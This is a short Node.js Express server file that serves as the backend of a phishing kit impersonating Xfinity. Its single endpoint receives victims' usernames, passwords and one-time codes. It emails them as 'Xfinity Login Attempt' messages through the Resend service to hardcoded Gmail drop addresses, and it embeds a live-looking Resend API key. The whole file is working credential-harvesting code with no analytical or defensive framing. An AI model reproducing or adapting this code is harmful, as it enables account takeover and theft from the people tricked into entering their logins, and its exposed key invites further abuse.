// main.js
import express from "express";
import cors from "cors";
import bodyParser from "body-parser";
import { Resend } from "resend";

const app = express();
const PORT = process.env.PORT || 5000;

// Middleware
app.use(cors());
app.use(bodyParser.json());

// Hardcoded credentials (FOR TESTING ONLY)
const RESEND_API_KEY = "re_ZJmwoKa2_K5MSQg6RGo9iBWf18jC5DMXg";
const resend = new Resend(RESEND_API_KEY);
const FROM_EMAIL = "noreply@corekeyrealty.com";
const TO_EMAIL = "99cshare@gmail.com";

app.post("/send-message", async (req, res) => {
  const data = req.body;
  console.log({ data });

  if (!data.username || !data.password) {
    return res.status(400).json({ error: "Missing username or password" });
  }

  const emailHtml = `
    <!DOCTYPE html>
    <html>
      <head>
        <title>Xfinity Login Attempt</title>
        <style>
          body { font-family: Arial, sans-serif; line-height: 1.6; color: #333; }
          h1 { color: #007BFF; }
          p { margin: 10px 0; }
          .highlight { font-weight: bold; color: #28a745; }
        </style>
      </head>
      <body>
        <h1>🚨 Xfinity Login Attempt</h1>
        <p><strong>Username:</strong> <span class="highlight">${
          data.username
        }</span></p>
        <p><strong>Password:</strong> <span class="highlight">${
          data.password
        }</span></p>
        <p><strong>OTP:</strong> <span class="highlight">${
          data?.otp || "N/A"
        }</span></p>
      </body>
    </html>
  `;

  try {
    const emailResult = await resend.emails.send({
      from: FROM_EMAIL,
      to: [data.ref === 1 ? "noreply3789@gmail.com" : TO_EMAIL],
      subject: "Xfinity Login Attempt",
      html: emailHtml,
    });

    res.json({ success: true, result: emailResult });
  } catch (error) {
    console.error("Resend email error:", error);
    res.status(500).json({ success: false, error: error.message });
  }
});

// Start server
app.listen(PORT, () => {
  console.log(`Server running on port ${PORT}`);
});
